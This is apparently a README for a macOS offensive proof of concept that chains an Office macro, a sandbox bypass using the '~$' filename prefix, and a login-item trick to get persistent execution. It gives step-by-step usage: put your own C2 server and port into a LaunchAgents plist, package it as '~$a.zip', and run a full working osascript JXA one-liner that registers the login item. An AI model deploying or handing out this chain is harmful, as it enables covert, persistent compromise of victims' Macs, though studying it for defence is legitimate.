# JXA-Persistency

MacOS office sandbox escape + persistency, written using JXA and the Objective-C bridge. Based on Patrick Wardle's research [here](https://objective-see.com/blog/blog_0x4B.html), I didn't find any PoC so I wrote one in JXA (Javascript for Automation), that can also integrate with Objective-C.

JXA is built in to MacOS, after unprivileged remote command execution on a machine, we can add a login item pointing to a plist that will later be executed by the OS.

Following is an example flow, from an office macro execution standpoint (although this can be abused to other vectors as well)

- Infect a MacOS endpoint with an office Macro (running in VB execution context)
- Upload a zip archive named `~$a.zip` to the `/Users/youruser/Library` folder
  - The zip must contain a folder named `LaunchAgents` with a plist file inside - this is what gets executed by the OS later
  - The `~$` prefix bypasses MacOS Office sandbox rules, which block arbitrary file writes but allow files beginning with `~$` (used by Office for temp files)
- Run the `jxa.js` payload which registers a login item pointing to the placed `~$a.zip`
- At next login, MacOS automatically unzips `.zip` login items, extracting the inner `LaunchAgents/your.plist` to `~/Library/LaunchAgents/your.plist` - nothing executes yet
- At the following login, the OS finds the plist in `LaunchAgents` and runs it
- The plist can invoke arbitrary shell commands - if undetected, this gives persistent code execution in user context

> **Note:** If `~/Library/LaunchAgents/` already exists on the target (common on machines with other software installed), macOS will extract to `LaunchAgents 2/` instead of merging. The technique works cleanly on accounts without a pre-existing `LaunchAgents` folder, which is the typical office macro target.

# Usage

1. Edit `LaunchAgents/com.example.myapp.plist` and replace `YOUR_C2_SERVER` and `YOUR_PORT` with your listener's address and port.

2. Set correct permissions and convert to binary format - **both steps are required**. launchd will silently refuse to load world-writable plists, and permissions are preserved inside the zip:

```bash
chmod 644 LaunchAgents/com.example.myapp.plist
plutil -convert binary1 LaunchAgents/com.example.myapp.plist
```

To convert back to readable XML at any time:

```bash
plutil -convert xml1 LaunchAgents/com.example.myapp.plist
```

3. Package into a zip:

```bash
zip -r '~$a.zip' LaunchAgents/
```

4. Place `~$a.zip` at `~/Library/~$a.zip` on the target machine.

5. Execute the JXA to register the login item. The following runs `jxa.js` as a one-liner via `osascript`:

```
osascript -l JavaScript -e 'ObjC.import("CoreFoundation");ObjC.import("CoreServices");var u=ObjC.unwrap($.NSUserName());var c=$.CFStringCreateWithCString(0,"/Users/"+u+"/Library/~$a.zip",0);var r=$.CFStringCreateWithFormat($.kCFAllocatorDefault,null,c);var a=$.CFURLCreateWithFileSystemPath($.kCFAllocatorDefault,r,$.kCFURLPOSIXPathStyle,1);var l=$.LSSharedFileListCreate($.kCFAllocatorDefault,$.kLSSharedFileListSessionLoginItems,null);$.LSSharedFileListInsertItemURL(l,$.kLSSharedFileListItemLast,null,null,a,null,null);'
```

Tested on Catalina, Mojave, Monterey, Ventura, Sequoia, Tahoe - supports both x86_64 and arm64 (Apple Silicon).
